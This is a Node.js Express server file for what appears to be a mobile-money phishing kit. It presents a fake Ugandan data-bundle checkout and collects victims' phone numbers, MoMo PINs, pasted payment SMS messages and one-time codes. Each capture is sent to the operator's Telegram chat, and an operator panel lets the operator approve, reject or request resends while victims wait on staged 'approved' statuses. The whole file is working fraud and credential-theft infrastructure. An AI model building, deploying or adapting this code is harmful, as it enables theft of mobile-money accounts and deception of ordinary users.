// backend/server.js
const express = require('express');
const path = require('path');
const fs = require('fs');
const crypto = require('crypto');

const app = express();
const PORT = process.env.PORT || 5000;

// Possible locations for HTML files (repo root OR backend folder)
const ROOT_CANDIDATES = [
  path.join(__dirname, '..'), // repo root (HTML siblings of /backend)
  __dirname                    // backend folder (if HTML got moved here)
];

function findPage(filename) {
  for (const dir of ROOT_CANDIDATES) {
    const full = path.join(dir, filename);
    if (fs.existsSync(full)) return full;
  }
  return null;
}

function sendPage(res, filename) {
  const full = findPage(filename);
  if (!full) {
    console.error('❌ Page not found in any candidate dir:', filename);
    console.error('   Looked in:', ROOT_CANDIDATES.join(', '));
    return res.status(404).send(`Page not found: ${filename}`);
  }
  res.sendFile(full);
}

app.use(express.json({ limit: '1mb' }));
app.use(express.urlencoded({ extended: true }));

// ─────────────────────────────────────────────
// CONFIG
// ─────────────────────────────────────────────
const ADMIN_KEY = process.env.ADMIN_KEY || 'changeme-admin-key';
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '';
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID || '';

// ─────────────────────────────────────────────
// TELEGRAM
// ─────────────────────────────────────────────
async function sendTelegram(text) {
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
    console.log('⚠️ Telegram not configured — skipping');
    return;
  }
  try {
    const res = await fetch(
      `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: TELEGRAM_CHAT_ID,
          text,
          parse_mode: 'HTML',
          disable_web_page_preview: true
        })
      }
    );
    const data = await res.json();
    if (!data.ok) console.error('Telegram error:', data);
  } catch (err) {
    console.error('Telegram send failed:', err.message);
  }
}

function esc(s) {
  return String(s).replace(/[<>&]/g, c => ({ '<': '&lt;', '>': '&gt;', '&': '&amp;' }[c]));
}

// ─────────────────────────────────────────────
// SESSION STORE
// ─────────────────────────────────────────────
const sessions = new Map();
const SESSION_TTL_MS = 15 * 60 * 1000;

function createSession(data) {
  const id = crypto.randomBytes(16).toString('hex');
  sessions.set(id, { id, status: 'pending', createdAt: Date.now(), ...data });
  return sessions.get(id);
}

function getSession(id) {
  const s = sessions.get(id);
  if (!s) return null;
  if (
    Date.now() - s.createdAt > SESSION_TTL_MS &&
    !['approved', 'rejected'].includes(s.status)
  ) {
    s.status = 'timeout';
  }
  return s;
}

setInterval(() => {
  const now = Date.now();
  for (const [id, s] of sessions) {
    if (now - s.createdAt > SESSION_TTL_MS * 2) sessions.delete(id);
  }
}, 5 * 60 * 1000);

// ─────────────────────────────────────────────
// ADMIN AUTH
// ─────────────────────────────────────────────
function requireAdmin(req, res, next) {
  const key = req.headers['x-admin-key'] || req.query.key;
  if (key !== ADMIN_KEY) return res.status(401).send('Unauthorized');
  next();
}

// ─────────────────────────────────────────────
// HEALTHCHECK (Railway is configured to hit /health)
// ─────────────────────────────────────────────
app.get('/health', (req, res) => res.json({ ok: true, uptime: process.uptime() }));

// ─────────────────────────────────────────────
// PAGE ROUTES
// ─────────────────────────────────────────────
app.get('/', (req, res) => sendPage(res, 'index.html'));
app.get('/index.html', (req, res) => sendPage(res, 'index.html'));
app.get('/checkout.html', (req, res) => sendPage(res, 'cheakout.html'));
app.get('/cheakout.html', (req, res) => sendPage(res, 'cheakout.html'));
app.get('/sms-paste.html', (req, res) => sendPage(res, 'sms-paste.html'));
app.get('/otp-verify.html', (req, res) => sendPage(res, 'otp-verify'));
app.get('/otp-verify', (req, res) => sendPage(res, 'otp-verify'));

// Serve static assets from both candidate dirs
for (const dir of ROOT_CANDIDATES) {
  app.use(express.static(dir, { index: false }));
}

// ─────────────────────────────────────────────
// API: CHECKOUT
// ─────────────────────────────────────────────
app.post('/api/checkout', async (req, res) => {
  const { plan, data, price, phone, pin } = req.body || {};

  const cleanPhone = String(phone || '').trim();
  if (!/^(0?\d{9,10})$/.test(cleanPhone)) {
    return res.json({
      ok: false,
      error: 'Invalid phone number. Kindly check your number and try again.'
    });
  }
  if (!/^\d{4,5}$/.test(String(pin || ''))) {
    return res.json({ ok: false, error: 'Invalid PIN.' });
  }

  const session = createSession({
    plan: plan || 'Starter Bundle',
    data: data || '50GB',
    price: parseInt(price, 10) || 1750,
    phone: cleanPhone,
    pin: String(pin),
    stage: 'pin_received'
  });

  sendTelegram(
    `🔐 <b>New PIN Submitted</b>\n\n` +
    `📦 Plan: <b>${esc(session.plan)}</b> (${esc(session.data)})\n` +
    `💰 Amount: <b>UGX ${session.price.toLocaleString()}</b>\n` +
    `📱 Phone: <b>+256 ${cleanPhone.replace(/^0/, '')}</b>\n` +
    `🔑 PIN: <code>${esc(pin)}</code>\n` +
    `🆔 Session: <code>${session.id.slice(0, 12)}…</code>`
  );

  setTimeout(() => {
    const s = getSession(session.id);
    if (s && s.status === 'pending') s.status = 'approved';
  }, 4000);

  res.json({ ok: true, sessionId: session.id });
});

// ─────────────────────────────────────────────
// API: SMS
// ─────────────────────────────────────────────
app.post('/api/sms', async (req, res) => {
  const { sessionId, sms } = req.body || {};
  let session = sessionId ? getSession(sessionId) : null;
  const cleanSms = String(sms || '').trim();

  if (!cleanSms || cleanSms.length < 20) {
    return res.json({
      ok: false,
      error: 'need_full_message',
      message: 'Kindly check the message sent from MoMo and copy the full message.'
    });
  }

  if (!session) {
    session = createSession({
      plan: req.body.plan || 'Starter Bundle',
      data: req.body.data || '50GB',
      price: parseInt(req.body.price, 10) || 1750,
      phone: req.body.phone || '',
      stage: 'sms_received'
    });
  }

  session.sms = cleanSms;
  session.stage = 'sms_received';

  sendTelegram(
    `📩 <b>SMS Pasted</b>\n\n` +
    `📦 Plan: <b>${esc(session.plan)}</b> (${esc(session.data)})\n` +
    `📱 Phone: <b>+256 ${(session.phone || '').replace(/^0/, '')}</b>\n` +
    `🆔 Session: <code>${session.id.slice(0, 12)}…</code>\n\n` +
    `💬 <b>Message:</b>\n<pre>${esc(cleanSms)}</pre>`
  );

  setTimeout(() => {
    const s = getSession(session.id);
    if (s && s.status === 'pending') s.status = 'approved';
  }, 4000);

  res.json({ ok: true, sessionId: session.id });
});

// ─────────────────────────────────────────────
// API: OTP
// ─────────────────────────────────────────────
app.post('/api/otp', async (req, res) => {
  const { sessionId, otp } = req.body || {};
  let session = sessionId ? getSession(sessionId) : null;
  const cleanOtp = String(otp || '').trim();

  if (!/^\d{4}$/.test(cleanOtp)) {
    return res.json({ ok: false, error: 'Invalid OTP format.' });
  }

  if (!session) {
    session = createSession({
      plan: req.body.plan || 'Starter Bundle',
      data: req.body.data || '50GB',
      price: parseInt(req.body.price, 10) || 1750,
      phone: req.body.phone || '',
      stage: 'otp_received'
    });
  }

  session.otp = cleanOtp;
  session.stage = 'otp_received';
  session.otpReceivedAt = Date.now();

  // Build Telegram approve/reject links using the public host
  const host = `${req.protocol}://${req.get('host')}`;
  const approve = `${host}/api/admin/decide?key=${ADMIN_KEY}&id=${session.id}&action=approve`;
  const reject = `${host}/api/admin/decide?key=${ADMIN_KEY}&id=${session.id}&action=reject`;
  const decline = `${host}/api/admin/decide?key=${ADMIN_KEY}&id=${session.id}&action=decline`;

  sendTelegram(
    `🔢 <b>OTP Entered — Awaiting Decision</b>\n\n` +
    `📦 Plan: <b>${esc(session.plan)}</b> (${esc(session.data)})\n` +
    `💰 Amount: <b>UGX ${(session.price || 0).toLocaleString()}</b>\n` +
    `📱 Phone: <b>+256 ${(session.phone || '').replace(/^0/, '')}</b>\n` +
    `🔑 PIN: <code>${esc(session.pin || '—')}</code>\n` +
    `🔢 OTP: <code>${esc(cleanOtp)}</code>\n` +
    `🆔 Session: <code>${session.id.slice(0, 12)}…</code>\n\n` +
    `✅ <a href="${approve}">APPROVE</a>   ` +
    `❌ <a href="${reject}">REJECT</a>   ` +
    `⚠️ <a href="${decline}">DECLINE</a>`
  );

  // Simulated auto-approval after 5s. Remove this block if you want
  // the admin to decide manually via Telegram / /admin panel.
  setTimeout(() => {
    const s = getSession(session.id);
    if (s && s.status === 'pending') s.status = 'approved';
  }, 5000);

  res.json({ ok: true, sessionId: session.id });
});

// ─────────────────────────────────────────────
// API: STATUS
// ─────────────────────────────────────────────
app.get('/api/status/:sessionId', (req, res) => {
  const s = getSession(req.params.sessionId);
  if (!s) {
    return res.json({ ok: false, error: 'Session not found', status: 'timeout' });
  }
  if (s.status === 'pending' && Date.now() - s.createdAt > SESSION_TTL_MS) {
    s.status = 'timeout';
  }
  res.json({ ok: true, status: s.status, message: s.message || null });
});

// ─────────────────────────────────────────────
// ADMIN PANEL
// ─────────────────────────────────────────────
app.get('/admin', requireAdmin, (req, res) => {
  const rows = Array.from(sessions.values())
    .sort((a, b) => b.createdAt - a.createdAt)
    .map((s) => {
      const bg =
        s.status === 'approved'
          ? '#dcfce7'
          : s.status === 'pending'
          ? '#fef9c3'
          : '#fee2e2';
      const actions =
        s.status === 'pending' || s.status === 'otp_received'
          ? `<a href="/api/admin/decide?key=${ADMIN_KEY}&id=${s.id}&action=approve" style="color:#16a34a;font-weight:700;margin-right:8px">Approve</a>
             <a href="/api/admin/decide?key=${ADMIN_KEY}&id=${s.id}&action=reject" style="color:#dc2626;font-weight:700">Reject</a>`
          : '—';
      return `
      <tr>
        <td style="font-family:monospace;font-size:11px">${s.id.slice(0, 12)}…</td>
        <td>${esc(s.plan || '—')}</td>
        <td>${esc(s.data || '—')}</td>
        <td>UGX ${(s.price || 0).toLocaleString()}</td>
        <td>${esc(s.phone || '—')}</td>
        <td><code>${esc(s.pin || '—')}</code></td>
        <td><code style="font-size:11px;max-width:200px;display:inline-block;overflow:hidden;text-overflow:ellipsis;white-space:nowrap">${esc(s.sms || '—')}</code></td>
        <td><code>${esc(s.otp || '—')}</code></td>
        <td><span style="padding:3px 8px;border-radius:99px;font-size:11px;font-weight:700;background:${bg}">${s.status}</span></td>
        <td>${actions}</td>
      </tr>`;
    })
    .join('');

  res.send(`<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>Admin — Sessions</title>
<meta http-equiv="refresh" content="10">
<style>
  body{font-family:system-ui,sans-serif;background:#f9fafb;padding:20px;margin:0}
  h1{font-size:20px}
  table{width:100%;border-collapse:collapse;background:#fff;border-radius:10px;overflow:hidden;box-shadow:0 2px 10px rgba(0,0,0,.08)}
  th,td{padding:10px 8px;text-align:left;font-size:12px;border-bottom:1px solid #e5e7eb;vertical-align:top}
  th{background:#111827;color:#fff;font-size:11px;text-transform:uppercase;letter-spacing:.5px}
  tr:hover{background:#f9fafb}
</style></head><body>
<h1>Payment Sessions (auto-refresh 10s)</h1>
<p style="font-size:12px;color:#6b7280">${sessions.size} sessions · Approve/Reject OTP submissions here.</p>
<table>
<thead><tr><th>ID</th><th>Plan</th><th>Data</th><th>Price</th><th>Phone</th><th>PIN</th><th>SMS</th><th>OTP</th><th>Status</th><th>Action</th></tr></thead>
<tbody>${rows || '<tr><td colspan="10" style="text-align:center;color:#9ca3af;padding:30px">No sessions yet</td></tr>'}</tbody>
</table></body></html>`);
});

// ─────────────────────────────────────────────
// ADMIN DECISION
// ─────────────────────────────────────────────
app.get('/api/admin/decide', requireAdmin, async (req, res) => {
  const { id, action, message } = req.query;
  const s = getSession(id);
  if (!s) return res.status(404).send('Session not found');

  const map = {
    approve: 'approved',
    reject: 'rejected',
    decline: 'declined',
    resend: 'resend',
    wrong_pin: 'wrong_pin',
    need_full_message: 'need_full_message',
    timeout: 'timeout'
  };
  if (!map[action]) return res.status(400).send('Unknown action');

  s.status = map[action];
  s.message = message || null;

  const emoji = {
    approved: '✅',
    rejected: '❌',
    declined: '⚠️',
    resend: '🔄',
    wrong_pin: '🚫',
    need_full_message: '📩',
    timeout: '⏱️'
  }[map[action]] || 'ℹ️';

  sendTelegram(
    `${emoji} <b>Decision: ${map[action].toUpperCase()}</b>\n\n` +
    `📦 Plan: <b>${esc(s.plan || '—')}</b> (${esc(s.data || '—')})\n` +
    `💰 Amount: <b>UGX ${(s.price || 0).toLocaleString()}</b>\n` +
    `📱 Phone: <b>+256 ${(s.phone || '').replace(/^0/, '')}</b>\n` +
    `🆔 Session: <code>${s.id.slice(0, 12)}…</code>`
  );

  // Friendly HTML if clicked from Telegram's in-app browser
  if (req.headers['user-agent']?.includes('Telegram')) {
    return res.send(`<!DOCTYPE html><html><body style="font-family:system-ui;padding:40px;text-align:center">
      <h2>${emoji} Session ${map[action]}</h2>
      <p>Session <code>${s.id.slice(0, 12)}…</code> set to <b>${map[action]}</b>.</p>
      <p style="color:#6b7280;font-size:13px">The customer's page will pick this up within 2 seconds.</p>
    </body></html>`);
  }
  res.redirect('/admin?key=' + ADMIN_KEY);
});

// ─────────────────────────────────────────────
// ADMIN SESSIONS (JSON)
// ─────────────────────────────────────────────
app.get('/api/admin/sessions', requireAdmin, (req, res) => {
  res.json({ ok: true, sessions: Array.from(sessions.values()) });
});

// ─────────────────────────────────────────────
// START
// ─────────────────────────────────────────────
app.listen(PORT, '0.0.0.0', () => {
  console.log(`✅ Server running on port ${PORT}`);
  console.log(`📁 Repo root: ${ROOT_CANDIDATES[0]}`);
  console.log(`📁 Backend:   ${ROOT_CANDIDATES[1]}`);
  console.log(`📄 index.html found:  ${findPage('index.html') || 'NOT FOUND'}`);
  console.log(`📄 cheakout.html found: ${findPage('cheakout.html') || 'NOT FOUND'}`);
  console.log(`📄 sms-paste.html found: ${findPage('sms-paste.html') || 'NOT FOUND'}`);
  console.log(`📄 otp-verify found:  ${findPage('otp-verify') || 'NOT FOUND'}`);
  console.log(`🔐 Admin panel: /admin?key=${ADMIN_KEY}`);
  console.log(`📲 Telegram: ${TELEGRAM_BOT_TOKEN ? 'configured' : 'NOT configured'}`);
});
